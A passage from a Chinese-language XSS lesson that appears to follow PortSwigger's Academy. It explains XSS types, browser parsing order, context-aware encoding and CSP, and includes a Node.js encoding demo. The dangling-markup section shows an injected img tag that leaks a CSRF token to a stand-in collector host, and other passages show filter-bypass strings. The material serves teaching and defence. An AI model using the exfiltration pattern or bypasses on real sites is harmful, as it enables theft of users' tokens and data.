# 跨站脚本漏洞原理、浏览器解析与防御（Cross-site scripting）

> 📍 **当前位置**：[首页](../../README.md) › [🧭 通关向导](../../LEARNING-PATH.md) › [补充支线](../README.md) › [W.5 PortSwigger Web 安全实验室（32 专题）](./README.md) › 第 6 / 32 课

> | 项目 | 内容 |
> | :--- | :--- |
> | **所属阶段** | [补充支线：Web / JavaScript 逆向方向](../README.md) |
> | **所属课程** | [W.3 PortSwigger Web Security Academy（全 32 个官网专题）](./README.md)（第 13 / 32 课） |
> | **原课程直达** | [Cross-site scripting — PortSwigger Web Security Academy](https://portswigger.net/web-security/cross-site-scripting) |
> | **时长 / 章节范围** | PortSwigger 官网专题（完整覆盖 `What is XSS`、`Proof of concept`、`Reflected / Stored / DOM-based XSS`、`Impact`、`Testing & Burp Suite`、`Content Security Policy`、`Dangling markup injection` 与 `Prevention`） |
> | **前置知识** | 熟悉 HTML 标签结构与基本 JavaScript DOM 语法，理解 HTTP 请求/响应报文及浏览器同源策略（SOP），掌握 Chrome DevTools `Network` 与 `Elements` 面板基础操作 |
> | **资料溯源与严谨度标注** | 基于 PortSwigger Web Security Academy 官网专题正文与小节大纲编写；文内上下文编码对比与 CSP 响应头生成实验均在本地 Node.js 环境中实测复现，授权靶场演练请通过官方 Web Security Academy 平台合法开展 |

---

## 本节学习目标

学完本课，你将能够：

1. 从浏览器**同源策略（Same-Origin Policy, SOP）**的底层边界出发，解释跨站脚本漏洞（XSS）为什么能够让外部不可信数据升级为站点信任域内的可执行代码。
2. 清晰区分**反射型（Reflected）**、**存储型（Stored）**与 **DOM 型（DOM-based）**三种 XSS 的完整数据链路，学会结合 Chrome DevTools 的原始 HTTP 响应与渲染后 DOM 树快速定位漏洞归属层。
3. 掌握授权评估中的无害概念验证（PoC）规范——理解为何 Chrome 92+ 对跨源 `iframe` 禁用了 `alert()` 而改用 `print()`，以及基于唯一探针字符串（Canary）识别不同解析上下文的系统化排查方法。
4. 深入理解浏览器**多阶段解析管线**（HTML 解析器 → URL 解析器 → JS 引擎）与**悬空标记注入（Dangling Markup Injection）**的成因，能够设计面向 HTML、属性、内联 JS 数据与 URL 的上下文感知安全编码方案。
5. 掌握**内容安全策略（CSP）**的核心指令（`script-src`、Nonce、`strict-dynamic`、`base-uri`、`object-src`）与常见配置误区，建立服务端编码 + 浏览器策略的纵深防御体系。

---

## 核心英文术语对照表

| 英文术语 | 中文含义 | 本课核心理解 |
| :--- | :--- | :--- |
| **Cross-Site Scripting (XSS)** | 跨站脚本漏洞 | 应用将不可信用户输入未安全处理即嵌入页面，导致受害者浏览器在目标站点同源上下文中执行非预期 JavaScript 的客户端代码注入缺陷 |
| **Same-Origin Policy (SOP)** | 同源策略 | 浏览器最核心的安全隔离模型，规定只有“协议、主机名、端口”三者完全一致的页面才能互访 DOM、Cookie 与同源响应数据；XSS 的本质即在信任域内执行脚本从而瓦解 SOP 隔离 |
| **Reflected XSS** | 反射型 XSS | 恶意或探针数据来源于当前单次 HTTP 请求，服务端未做上下文编码便直接拼接进本次即时响应页面中 |
| **Stored XSS** | 存储型 XSS | 不可信数据先被持久化保存至数据库、日志或评论表，随后在任意其他用户浏览对应页面时被服务端读取并下发至浏览器执行 |
| **DOM-based XSS** | DOM 型 XSS | 漏洞完全位于前端 JavaScript 逻辑中，客户端脚本将攻击者可控来源（Source）直接写入危险 DOM 汇聚点（Sink），服务端原始 HTML 中可能根本不含注入载荷 |
| **Proof of Concept (PoC)** | 概念验证载荷 | 授权安全测试中用于最小化、无害地证明代码执行能力成立的探针（如调用 `alert()` 或兼容 Chrome 92+ 跨源框架限制的 `print()`） |
| **XSS Context** | XSS 注入上下文 | 输入数据最终落入页面语法树的具体位置（HTML 文本节点、HTML 属性值、内联 JS 字符串、URL 协议位等），它直接决定合法的边界字符与所需的编码规则 |
| **Context-Aware Output Encoding** | 上下文感知输出编码 | 在数据输出到页面的最后一刻，依据所处具体解析上下文（HTML / 属性 / JS / URL）施加对应转义规则，而非依赖全局关键词黑名单 |
| **Content Security Policy (CSP)** | 内容安全策略 | 通过 HTTP 响应头下发给浏览器的白名单策略机制，用于限制脚本加载来源、禁止内联脚本执行并收敛数据外发目标，是缓解 XSS 影响的关键纵深防线 |
| **CSP Nonce** | CSP 一次性随机数 | 服务端为每次 HTTP 响应动态生成的不可预测随机令牌，仅携带匹配 `nonce` 属性的 `<script>` 标签才被浏览器允许执行 |
| **Dangling Markup Injection** | 悬空标记注入 | 在无法直接执行脚本（如受严格 CSP 限制）时，通过注入未闭合的 HTML 标签属性，利用解析器贪婪匹配特性吞并后续页面敏感标记数据的技术 |
| **Canary String** | 追踪探针字符串 | 由唯一无害字母数字组成的标识串（如 `probe7x9q`），用于在响应源码与 DOM 树中快速搜索输入点回显位置并分析转义行为 |
| **HttpOnly Cookie** | 仅 HTTP 可读 Cookie | 带有 `HttpOnly` 标志的 Cookie 无法通过 `document.cookie` 被客户端脚本直接读取，可缓解纯凭据窃取，但无法阻止同源脚本代发敏感业务请求 |

---

## 一、XSS 的本质：浏览器为什么会错把“数据”当成“代码”？

在 Web 安全体系中，浏览器用**同源策略（Same-Origin Policy, SOP）**在互不信任的网站之间筑起高墙：站点 `https://untrusted.test` 中的 JavaScript 无法读取 `https://bank.example` 的页面 DOM、无法读取同源接口返回的私密 JSON，也无法读取表单里的防 CSRF 令牌。

**跨站脚本漏洞（Cross-Site Scripting, XSS）**之所以长期高居 Web 高危漏洞榜首，正是因为它从**内部瓦解了同源策略**。只要受信任站点 `https://bank.example` 在组装网页时，不小心将外部输入的“纯数据”原封不动地拼接进 HTML 或 JavaScript 语法结构中，受害者的浏览器就无法分辨哪段脚本是站长写的、哪段脚本是外部拼接进去的——浏览器会一视同仁地以 `https://bank.example` 的完全同源身份执行该段脚本。

### 1.1 安全影响边界与常见认知误区

根据 PortSwigger 专题对 `What can XSS be used for?` 与 `Impact of XSS vulnerabilities` 的系统总结，一旦任意脚本在受害者浏览器内执行，在当前同源上下文中可能引发的风险包括：

- **冒充受害者执行任意业务操作**：脚本无需知道用户密码，直接调用 `fetch()` 携带浏览器自动附带的会话 Cookie，发起改密、修改绑定邮箱、创建管理员账号或调用管理后台接口等请求。
- **读取受害者可见的一切同源数据**：遍历当前页面 DOM，或异步请求同源个人资料、订单、站内信接口并读取响应体。
- **读取或篡改页面内嵌凭据与令牌**：读取非 `HttpOnly` 的会话 Cookie，或抓取页面隐藏表单中的 CSRF Token 以进一步发起状态变更请求。
- **劫持登录表单与页面交互**：动态替换页面 DOM 内容，伪造受信任域名下的二次验证弹窗诱导用户输入敏感凭据。

漏洞的实际严重程度高度依赖**应用性质与受害者权限等级**：在一个纯匿名静态信息展示页中，XSS 的实际危害相对有限；但在网银系统、企业 SaaS 控制台或面向高权限管理员（如后台工单审核员查看用户提交内容）的场景下，存储型 XSS 往往直接导致整个应用管理权失陷。

> [!WARNING]
> **避坑指南：不要迷信 `HttpOnly` 就能“免疫”XSS！**
> 很多初学者以为给 Session Cookie 加上 `HttpOnly` 属性后，XSS 就没有危害了。这是非常危险的误解：`HttpOnly` 确实能阻止脚本通过 `document.cookie` 直接把 Cookie 字符串读走，但它**完全无法阻止运行在同源上下文中的脚本调用 `fetch('/api/admin/action', { method: 'POST', credentials: 'include', ... })`**——因为浏览器在发送同源请求时会自动附带 `HttpOnly` Cookie。因此 `HttpOnly` 只是纵深防御的一环，绝对不能替代根治 XSS。

---

## 二、三大 XSS 类型的数据链路对比

PortSwigger 将 XSS 划分为三种经典类型。站在架构与逆向分析视角，三者最核心的区别在于**“不可信数据从哪里来、经过谁存储或转发、最终在哪一层被解释为可执行代码”**。

```mermaid
flowchart TD
    subgraph R["1. Reflected XSS（反射型）"]
        R1["HTTP 请求参数携带输入"] --> R2["服务端即时拼接至 HTML 响应"]
        R2 --> R3["浏览器解析响应并执行脚本"]
    end

    subgraph S["2. Stored XSS（存储型）"]
        S1["提交输入至评论或表单接口"] --> S2["服务端持久化写入数据库"]
        S2 --> S3["其他用户访问展示页面"]
        S3 --> S4["服务端取出数据渲染到 HTML 并触发执行"]
    end

    subgraph D["3. DOM-based XSS（DOM 型）"]
        D1["客户端可控源 location.search 或 hash"] --> D2["前端 JS 读取源数据并处理"]
        D2 --> D3["写入危险 Sink 如 innerHTML 或 eval"]
        D3 --> D4["浏览器直接更新 DOM 触发执行"]
    end
```

### 2.1 Reflected XSS（反射型 XSS）

反射型 XSS 是结构最简单的一类：服务端从当前 HTTP 请求（如 URL 查询参数 `?search=...`、路径或表单字段）接收输入，不做恰当转义便直接回显在当次 HTTP 响应的 HTML 中。

假设某搜索接口后端存在如下脆弱拼接逻辑：

```http
GET /search?q=probe7x HTTP/1.1
Host: lab.example.local
```

服务端直接返回：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=utf-8

<h1>搜索结果：probe7x</h1>
```

如果响应未对 `<`、`>` 等 HTML 元字符进行实体编码，当查询参数中包含合法 HTML/脚本标签时，浏览器会直接将其当作页面自身脚本执行。反射型 XSS 通常需要诱导用户点击特定构造的 URL（或提交外部页面自动发起的表单）才能触发。

### 2.2 Stored XSS（存储型 XSS）

存储型 XSS（又称持久型 XSS，Persistent XSS）不依赖单次恶意链接诱导。不可信数据先经由评论区、用户名、工单描述、文件元信息甚至被后台日志分析界面展示的 `User-Agent` / `Referer` HTTP 头写入数据库；之后，**每一个浏览该展示页的正常用户（或后台审计管理员）**只要打开合法站内页面，服务端就会从数据库取出原样数据拼进 HTML，使其自动在受害者浏览器中触发。

因此，在真实安全定级中，存储型 XSS 的危害评分通常远高于反射型 XSS——因为它无需额外社会工程学交互，且能跨权限边界波及高权限管理员。

### 2.3 DOM-based XSS（DOM 型 XSS）

DOM 型 XSS 的根源不在服务端模板拼接，而在**客户端 JavaScript 代码**。服务端返回的原始 HTML 和 JS 文件本身完全是静态、干净的，但页面加载后，前端脚本主动从 `location.search`、`location.hash`、`document.referrer` 等**源（Source）**读取数据，随后不安全地塞进了 `element.innerHTML`、`document.write()` 或 `eval()` 等**危险汇聚点（Sink）**。

由于 `location.hash`（URL 中 `#` 后面的片段）根本不会被浏览器发往服务器，服务端日志、反向代理和传统 WAF 对基于 Hash 的 DOM XSS 往往**完全失明**。关于污点流（Taint Flow）及更多非 XSS 类 DOM 漏洞，我们将在下一课《14 DOM-based vulnerabilities》中做更深度的专题拆解。

> [!TIP]
> **逆向视角衔接：一秒区分服务端 XSS 与 DOM 型 XSS**
> 在 Chrome DevTools 分析页面回显点时，请养成对比两个视图的习惯：
> 1. 打开 **Network 面板 → 选中主文档请求 → Response 标签**（或按 `Ctrl+U` 查看原始源码 `View Page Source`），搜索你输入的探针字符串 `probe7x`。
> 2. 再打开 **Elements 面板**（浏览器经 JS 动态执行后的实时 DOM 树），按 `Ctrl+F` 搜索 `probe7x`。
> - 如果 `probe7x` 同时出现在 **原始 HTTP 响应** 和 **Elements 树** 中，说明是服务端回显（指向 Reflected / Stored XSS 排查方向）；
> - 如果 **原始 HTTP 响应中完全搜不到**，只在 **Elements 树** 里出现，那几乎可以 100% 锁定是由前端 JS 动态写入的 **DOM 型数据流**，此时应立刻切到 `Sources` 面板全局搜索关键词或给节点打 **DOM 断点（Subtree modifications）**追踪写入栈！

---

## 三、授权验证（PoC）规范与 Chrome 92+ 的机制演进

在 PortSwigger 授权靶场或企业合法渗透测试中，验证 XSS 并不需要、也绝不应编写任何窃取凭据或破坏业务的恶意载荷。安全研究员只需要触发一个**无害、可视、可观测**的 JavaScript 原生函数调用作为概念验证（Proof of Concept, PoC）。

长期以来，业界最常用的无害验证函数是 `alert(1)` 或 `alert(document.domain)`（后者还能顺便确认脚本执行的精确源域名）。但 PortSwigger 在本专题专门强调了一个许多旧教材未曾更新的浏览器安全变更：

- **Chrome 92+ 的跨源 `iframe` 弹窗限制（2021 年 7 月起）**：现代 Chromium 内核为了防止第三方广告或恶意嵌入页滥用阻塞式弹窗，**禁止跨源 `iframe` 内部调用 `alert()`、`confirm()` 和 `prompt()`**。如果测试场景涉及跨源框架嵌页触发 XSS，在 Chrome 中调用 `alert()` 会被浏览器静默忽略，并在 Console 输出 `A different origin subframe tried to create a JavaScript dialog. This is no longer allowed and was blocked.` 拦截警告。
- **推荐替代方案：`print()`**：浏览器打印对话框调用 `window.print()` 未受上述跨源弹窗封禁策略影响，且同样无害、易观测。因此 PortSwigger 官方靶场（后端模拟受害者采用 Headless Chrome）全面支持使用 `print()` 作为跨源场景下的标准 PoC 验证函数；在本地调试自身应用时，也可结合 `console.log('[XSS-POC]', origin)` 进行无阻塞取证。

---

## 四、浏览器多阶段解析管线与上下文分析方法

发现并彻底修复 XSS 的核心技能，不是死记硬背成百上千条绕过字典，而是**像浏览器一样按顺序解析网页**。浏览器并不是把一份 HTML 文档一次性喂给单一解析器，而是让数据依次穿过多个相互独立的解析引擎：

```mermaid
sequenceDiagram
    participant Net as "HTTP 响应字节流"
    participant HTML as "HTML 解析器"
    participant URL as "URL 解析器"
    participant JS as "JavaScript 引擎"
    participant CSP as "CSP 策略检查器"

    Net->>HTML: "1. 依据 Content-Type 与字符集词法切分标签与属性"
    HTML->>HTML: "2. 对属性值与 RCDATA 执行 HTML 实体解码"
    HTML->>URL: "3. 将 href 或 src 属性值交由 URL 解析器识别协议与百分号解码"
    HTML->>CSP: "4. 遇到脚本块或事件处理器时校验 CSP 策略"
    CSP-->>JS: "5a. 策略允许（匹配 Nonce 或源白名单）则交由 JS 引擎编译执行"
    CSP--xHTML: "5b. 策略拒绝则阻断执行并触发 SecurityPolicyViolation 事件"
```

### 4.1 为什么“解析顺序”决定一切？

理解上面这张时序图，你就能立刻看透 Web 安全与 JS 逆向中最常令人困惑的三个现象：

1. **HTML 解析器优先于 JS 引擎，且完全不懂 JS 字符串引号**：
   如果后端把用户输入放进 `<script>const msg = "...";</script>`，即便后端用 `JSON.stringify()` 正确转义了双引号 `\"`，只要输入中包含 `</script>` 字面量，处于第 1 阶段的 **HTML 解析器** 一看到 `</script>` 就会立刻结束当前 `<script>` 元素！后面的内容便脱离了 JS 字符串上下文，直接回到 HTML 标签上下文。
2. **HTML 事件属性中的实体先被 HTML 解析器解码**：
   对于 `<button onclick="show('USER_INPUT')">` 这类内联事件属性，浏览器在第 2 阶段解析属性时，会先把 HTML 实体（例如 `&#x27;` 或 `&apos;`）还原成真实字符 `'`，**然后再把还原后的纯文本送给 JS 引擎执行**！这意味着在事件处理器属性里只做 HTML 实体编码根本挡不住单引号闭合，必须先做 JS 字符串转义，再做 HTML 属性编码（或更推荐彻底弃用内联 `on*` 事件，改用 `addEventListener` 配合 `data-*` 属性）。
3. **URL 属性中的伪协议风险**：
   对于 `<a href="USER_INPUT">`，即使后端把 `<`、`>`、`"`、`'` 全部转义得滴水不漏，只要输入是 `javascript:print()`，完全不含任何尖括号或引号，HTML 编码后原封不动，最终进入第 3 阶段的 URL 解析器就会被识别为可执行 `javascript:` 伪协议。

### 4.2 系统化审计与测试四步法（人工 + DevTools / Burp Suite）

在授权靶场或代码审计中，排查一处输入点是否存在 XSS 隐患应遵循严谨的四步法，而不是盲目乱贴测试串：

1. **投递唯一无害探针（Canary Injection）**：向目标参数（Query、POST 表单、JSON 字段、可控 Header）发送一段不易与页面正常文案冲突的纯字母数字串，如 `probe7x9q`。
2. **全量定位回显点与解析上下文**：在 Burp Proxy History / Repeater 响应面板（以及 DevTools `Elements` 面板）中搜索 `probe7x9q`，逐一记录每一个回显位置所处的精确上下文：
   - **HTML 标签之间（文本节点）**：`<p>probe7x9q</p>` → 需关注 `<`、`>` 是否被编码。
   - **HTML 属性值内部**：`<input value="probe7x9q">` → 需关注外层引号（双引号 `"`、单引号 `'` 或无引号时的空格）是否被转义；若处于 `href`/`src`/`action` 属性，还要额外检查协议白名单。
   - **内联 `<script>` 代码块内部**：`<script>var x = 'probe7x9q';</script>` → 需同时检查 `</script>` 尖括号边界、引号边界与反斜杠 `\` 边界（防止仅转义单引号未转义 `\` 导致 `\'` 变成 `\\'` 发生逃逸）。
   - **特定非解析区域或模板引擎**：例如 `<textarea>`、`<title>`、`<!-- 注释 -->`，或 AngularJS/Vue 等前端客户端模板表达式上下文。
3. **最小字符集探测边界行为**：不要一上来发复杂标签，而是发送无害字符组合（如 `probe7x"'<>\/`），观察响应源码中究竟哪些字符被转义、哪些被原样保留、哪些被服务端过滤删除。
4. **结合自动化辅助工具复核**：PortSwigger 官网指出，在实际大规模站点审计中，可借助 **Burp Suite Scanner**（针对服务端反射/存储型注入点自动探测上下文）与内置浏览器插件 **DOM Invader**（自动监控客户端 Source 到 Sink 的污点流）与人工复核形成互补。

---

## 五、本地实测实验：四大上下文的边界破坏与安全编码对比

为了把“上下文感知输出编码（Context-Aware Output Encoding）”与动态 Nonce CSP 彻底落到实处，下面给出一段零依赖、可直接用 `node` 在本地运行的教学实验代码。它直观对比了同一段包含边界符号的探针串 `probe7x"'><\/script>` 在四种常见 Web 输出上下文中的处理差异。

```javascript
// ============================================================================
// 文件名参考：xss_context_encoding_demo.js
// 本地教学实验：不同 HTML / JS / URL 解析上下文的边界破坏与安全编码对比
// 运行方式：node xss_context_encoding_demo.js
// ============================================================================

const crypto = require('crypto');

// 1. HTML 实体编码函数（覆盖 5 个核心 HTML 边界字符）
function escapeHtml(raw) {
  return String(raw)
    .replace(/&/g, '&amp;')   // 必须最先转义 &，避免后续实体中的 & 被二次破坏
    .replace(/</g, '&lt;')    // 阻断新标签开启或 </script> 闭合
    .replace(/>/g, '&gt;')    // 阻断标签结束符
    .replace(/"/g, '&quot;')  // 阻断双引号属性值逃逸
    .replace(/'/g, '&#x27;'); // 阻断单引号属性值逃逸
}

// 2. 面向 <script> 内联数据的安全 JSON 序列化函数
function safeInlineJson(data) {
  // JSON.stringify 负责转义双引号、反斜杠与换行符；
  // 额外把 <、>、& 及 ES 行分隔符转为 Unicode 转义，防止 HTML 解析器提前识别 </script>
  return JSON.stringify(data)
    .replace(/</g, '\\u003c')
    .replace(/>/g, '\\u003e')
    .replace(/&/g, '\\u0026')
    .replace(/\u2028/g, '\\u2028')
    .replace(/\u2029/g, '\\u2029');
}

// 3. URL 协议白名单校验（阻断 javascript: / data: / vbscript: 等危险伪协议）
function sanitizeHrefUrl(rawUrl, fallback = '/') {
  try {
    // 统一剥离 ASCII 控制字符并裁剪空白，防止浏览器容错解析绕过前缀检查
    const trimmed = String(rawUrl).replace(/[\u0000-\u001F\u007F]+/g, '').trim();
    const parsed = new URL(trimmed, 'https://example.local');
    // 严格限制仅放行 http: 与 https: 协议
    if (parsed.protocol === 'http:' || parsed.protocol === 'https:') {
      return parsed.href;
    }
    return fallback;
  } catch {
    return fallback;
  }
}

// 4. 生成每次请求唯一的密码学安全 CSP Nonce 与纵深安全响应头
function buildSecurityHeaders() {
  // 至少 128 bit (16 字节) 随机熵，避免被猜测
  const nonce = crypto.randomBytes(16).toString('base64');
  return {
    nonce,
    headers: {
      'Content-Type': 'text/html; charset=utf-8',
      'X-Content-Type-Options': 'nosniff',
      'Content-Security-Policy': [
        "default-src 'self'",
        `script-src 'nonce-${nonce}' 'strict-dynamic'`,
        "object-src 'none'",
        "base-uri 'none'",
        "frame-ancestors 'none'"
      ].join('; ')
    }
  };
}

// --- 开始本地演示 ---
const canaryInput = `probe7x"'><\/script>`;
const protoInput = '  javascript:print()';

console.log('=== [1] HTML 文本节点安全编码 ===');
console.log(`<p>搜索关键词：${escapeHtml(canaryInput)}</p>\n`);

console.log('=== [2] HTML 双引号属性安全编码 ===');
console.log(`<input name="q" value="${escapeHtml(canaryInput)}">\n`);

console.log('=== [3] 内联 <script> 数据上下文对比 ===');
console.log('错误做法（直接拼接未处理 </script> 的 JSON）:');
console.log(`<script>const q = ${JSON.stringify(canaryInput)};</script>`);
console.log('正确做法（safeInlineJson 转义尖括号防止 HTML 解析器提前闭合脚本块）:');
console.log(`<script>const q = ${safeInlineJson(canaryInput)};</script>\n`);

console.log('=== [4] href URL 上下文协议校验 ===');
console.log(`输入 "${protoInput}"  => 校验结果: "${sanitizeHrefUrl(protoInput)}"`);
console.log(`输入 "https://portswigger.net/web-security" => 校验结果: "${sanitizeHrefUrl('https://portswigger.net/web-security')}"\n`);

console.log('=== [5] 动态 Nonce CSP 响应头示例 ===');
const sec = buildSecurityHeaders();
console.log(`Nonce 示例长度: ${sec.nonce.length} chars`);
console.log(`CSP 策略: ${sec.headers['Content-Security-Policy']}`);
```

在 Node.js v18 下的真实运行输出如下：

```text
=== [1] HTML 文本节点安全编码 ===
<p>搜索关键词：probe7x&quot;&#x27;&gt;&lt;/script&gt;</p>

=== [2] HTML 双引号属性安全编码 ===
<input name="q" value="probe7x&quot;&#x27;&gt;&lt;/script&gt;">

=== [3] 内联 <script> 数据上下文对比 ===
错误做法（直接拼接未处理 </script> 的 JSON）:
<script>const q = "probe7x\"'></script>";</script>
正确做法（safeInlineJson 转义尖括号防止 HTML 解析器提前闭合脚本块）:
<script>const q = "probe7x\"'\u003e\u003c/script\u003e";</script>

=== [4] href URL 上下文协议校验 ===
输入 "  javascript:print()"  => 校验结果: "/"
输入 "https://portswigger.net/web-security" => 校验结果: "https://portswigger.net/web-security"

=== [5] 动态 Nonce CSP 响应头示例 ===
Nonce 示例长度: 24 chars
CSP 策略: default-src 'self'; script-src 'nonce-56KgOjtNS9LLpiFHx87arg==' 'strict-dynamic'; object-src 'none'; base-uri 'none'; frame-ancestors 'none'
```

请仔细观察第 `[3]` 组的输出差异：在“错误做法”中，`JSON.stringify` 虽然把双引号转义成了 `\"`，但 `</script>` 原封不动地暴露在 HTML 文本流里；而 `safeInlineJson` 将 `<` 与 `>` 替换为合法的 JS 字符串 Unicode 转义 `\u003c` 与 `\u003e`，HTML 解析器不会提前闭合 `<script>` 块，同时 JS 引擎解析字符串变量 `q` 时仍然能准确还原出原始字符，完美兼顾了**功能保真**与**语法隔离**！

---

## 六、内容安全策略（CSP）与悬空标记注入（Dangling Markup Injection）

当大型遗留系统难以在一夜之间修复全部模板拼接隐患时，**内容安全策略（Content Security Policy, CSP）**是最核心的浏览器侧纵深缓解防线；而**悬空标记注入**则是理解 HTML 解析器边界与 CSP 局限性的经典切入点。

### 6.1 CSP 核心机制与常见薄弱配置

CSP 通过 HTTP 响应头 `Content-Security-Policy` 告知浏览器“页面只信任哪些来源的资源”。下表汇总了防御 XSS 与相关标记注入最关键的指令：

| CSP 指令 | 核心防御职责 | 安全推荐写法 | 常见薄弱配置隐患 |
| :--- | :--- | :--- | :--- |
| **`script-src`** | 限制可执行 JavaScript 的来源（脚本文件、内联代码、`eval`） | `'nonce-<随机值>' 'strict-dynamic'` | 包含 `'unsafe-inline'`（内联脚本直接解禁）、`'unsafe-eval'`，或放行托管 JSONP / 旧版 JS 库的公共 CDN 域名 |
| **`default-src`** | 作为未单独声明指令的兜底默认策略 | `'self'` 或 `'none'` | 缺失 `default-src` 导致 `img-src` / `connect-src` 等外发通道完全敞开 |
| **`object-src`** | 限制 `<object>`、`<embed>` 等插件对象加载 | `'none'` | 未禁用时可能引入旧式插件或嵌入式活动内容绕过 |
| **`base-uri`** | 限制 `<base href="...">` 标签可指定的基准 URL | `'none'` 或 `'self'` | **极易遗漏！**若未限制 `base-uri`，即便无法执行内联脚本，注入一个 `<base href="https://untrusted.test/">` 仍可劫持页面所有相对路径 `<script src="/static/app.js">` 的加载目标 |
| **`frame-ancestors`** | 限制哪些站点允许通过 `<iframe>` 嵌入当前页面 | `'none'` 或指定受信任域名 | 缺失时容易叠加点击劫持（Clickjacking）风险 |

> [!TIP]
> **逆向视角衔接：在 F12 DevTools 中审查目标站点的 CSP 策略**
> 拿到任意 Web 目标时，打开 Chrome DevTools 的 `Network` 面板点击主 HTML 请求，在 `Response Headers` 中查看是否存在 `Content-Security-Policy` 或 `Content-Security-Policy-Report-Only`。
> - 若看到 `Report-Only`，意味着策略当前仅上报日志而不做实际拦截；
> - 若在 `Console` 中看到红色报错 `Refused to execute inline script because it violates the following Content Security Policy directive...`，这正是你在做前端 Hook 或安全审计时判断脚本受限于浏览器策略而非语法错误的直接信号。

### 6.2 悬空标记注入（Dangling Markup Injection）原理解析

假设页面存在 HTML 注入缺陷，但严格配置的 CSP 彻底封死了所有 `<script>`、内联事件处理器及第三方脚本加载——此时 HTML 注入就完全无害了吗？PortSwigger 专题给出的答案是**否定**的，典型代表就是**悬空标记注入（Dangling Markup Injection）**。

其核心原理基于 HTML 解析器处理**未闭合属性引号**时的贪婪行为：

```text
原始正常页面片段：
  <input type="text" name="user" value="[可控注入点]">
  <form action="/transfer" method="POST">
    <input type="hidden" name="csrf_token" value="9f8a7c6b5e4d">
  </form>
  <a href='/logout'>退出</a>

当可控点注入了未闭合单引号的 HTML 标签（教学机理示意）：
  "><img src='https://collector.example/log?leak=

HTML 解析器拼接后的实际语法视角：
  <input type="text" name="user" value=""><img src='https://collector.example/log?leak=">
  <form action="/transfer" method="POST">
    <input type="hidden" name="csrf_token" value="9f8a7c6b5e4d">
  </form>
  <a href='/logout'>退出</a>   <-- 直到遇见 href=' 中的第一个单引号才闭合 src 属性，随后的 > 闭合 <img> 标签！
```

可以看到，整个过程**完全没有执行任何一行 JavaScript**！HTML 解析器将 `src='` 之后直到页面下方下一个同类型单引号之间的全部原始 HTML 源码（包括隐藏表单里的 `csrf_token` 或敏感用户数据），统统吞并成了 `<img>` 标签的 URL 查询参数并尝试对外发起资源请求。

**防御悬空标记注入的工程组合拳**：
1. 根本修复：严格对所有动态输出做 HTML 上下文编码，彻底杜绝 HTML 标签注入。
2. 浏览器原生缓解：现代 Chrome 已禁止 URL 中同时包含原始换行符 `\n` 与小于号 `<` 的图片/外部资源请求，有效阻断了大量经典跨行悬空标记请求。
3. 严格 CSP 约束外发通道：配置 `img-src 'self'`、`default-src 'self'` 与 `base-uri 'none'`，即使存在标记注入也不允许向未知外部域名发起图片或表单请求。

---

## 七、系统化 XSS 纵深防御架构（How to Prevent XSS）

在现代软件工程中，防范 XSS 绝不能依赖“手写正则删除 `<script>` 关键字”（这类黑名单极易因大小写、嵌套标签 `<scr<script>ipt>`、无空格事件属性或非 `<script>` 标签如 `<svg>`/`<img>` 而崩溃）。一套经过工业界验证的 XSS 防御体系必须包含以下五道防线：

1. **输出阶段实施上下文感知编码（最核心防线）**：
   - 优先使用支持**自动上下文转义（Auto-Escaping）**的现代模板引擎与前端框架（如 React JSX、Vue 模板、Go `html/template`、Jinja2 `autoescape=True`）。
   - 严守安全红线：**所有 HTML 属性值必须始终用双引号包裹**（无引号属性如 `<div title=USER>` 允许空格直接开启新属性）；内联 JSON 数据务必转义 `<`、`>`、`&`。
2. **严控前端框架“逃生舱”与富文本净化**：
   - React 的 `dangerouslySetInnerHTML`、Vue 的 `v-html`、原生 DOM 的 `innerHTML` / `outerHTML` / `document.write()` 都会绕过框架自带的安全转义。
   - 若业务确需展示用户提交的富文本（如 Markdown 渲染结果或富文本编辑器 HTML），**不要自己写正则清洗**，而应使用经过严格审计的 DOM 解析级净化库（如前端使用 **DOMPurify**，后端采用白名单 AST 净化器），并仅保留安全的标签与属性子集。
3. **输入阶段执行严格类型与协议白名单校验**：
   - 数字 ID 强制转整型，枚举值查白名单，邮箱/用户名用严格正则约束格式；
   - 任何用于 `href`、`src`、`action` 或跳转目标的 URL，必须经过标准 URL 解析器验证协议严格属于 `http:` 或 `https:`（拒绝 `javascript:`、`data:`、`vbscript:`）。
4. **正确声明响应头阻止 MIME 嗅探**：
   - 对于 JSON API 响应，务必返回 `Content-Type: application/json; charset=utf-8` 加上 `X-Content-Type-Options: nosniff`，防止浏览器将包含 HTML 片段的 JSON 或纯文本响应误嗅探并当作 `text/html` 渲染执行。
5. **部署严格 CSP 与 Trusted Types 纵深兜底**：
   - 启用基于每次请求随机 Nonce 的 `script-src 'nonce-...' 'strict-dynamic'`、关闭 `object-src 'none'` 与 `base-uri 'none'`，并逐步在复杂 SPA 前端中引入浏览器原生 **Trusted Types**（下一课重点展开）收口危险 DOM Sink。

> [!WARNING]
> **避坑指南：XSS、CSRF 与 SQL 注入切勿混为一谈**
> PortSwigger 官网在 `Common questions` 中特意澄清了初学者常混淆的概念边界：
> - **XSS vs CSRF**：CSRF（跨站请求伪造）是让外部站点诱导受害者浏览器向目标站发起**单向状态变更请求**，攻击者受同源策略限制通常**看不到响应结果**，通过 Anti-CSRF Token 或 `SameSite` Cookie 即可有效防御；而 **XSS 是在目标站内部直接运行脚本**，既能读取响应也能轻松窃取页面里的 CSRF Token，因此**防 CSRF 机制挡不住 XSS**！
> - **XSS vs SQLi**：SQL 注入发生在**服务端数据库解释层**，修复手段是参数化查询（Prepared Statements）；XSS 发生在**客户端浏览器解析层**，修复手段是上下文感知输出编码与安全 DOM 操作。两者必须分别在各自出口层做针对性防护，不能互相替代。

---

## 课后动手小练习

### 练习 1：一眼识别上下文编码盲区
某页面服务端将 URL 参数 `username` 输出到了以下 3 个位置，并且开发团队统一调用了同一个 `escapeHtml()` 函数（将 `& < > " '` 转为对应 HTML 实体）：

- **位置 A**：`<span class="user">{{ escapeHtml(username) }}</span>`
- **位置 B**：`<a href="{{ escapeHtml(username) }}">个人主页</a>`
- **位置 C**：`<button onclick="greet('{{ escapeHtml(username) }}')">打招呼</button>`

请结合浏览器的多阶段解析管线，判断位置 A、B、C 分别是否安全？对于不安全的位置，请说明底层解析原因以及正确的重构方案。

<details>
<summary>点击查看参考答案与解析</summary>

1. **位置 A（HTML 文本节点）——安全**：
   `escapeHtml` 已经将 `<`、`>`、`&` 等 HTML 标签界定符编码为实体，浏览器 HTML 解析器只会将其作为纯文本节点渲染，无法开启新标签或脚本块。
2. **位置 B（`href` URL 属性上下文）——不安全**：
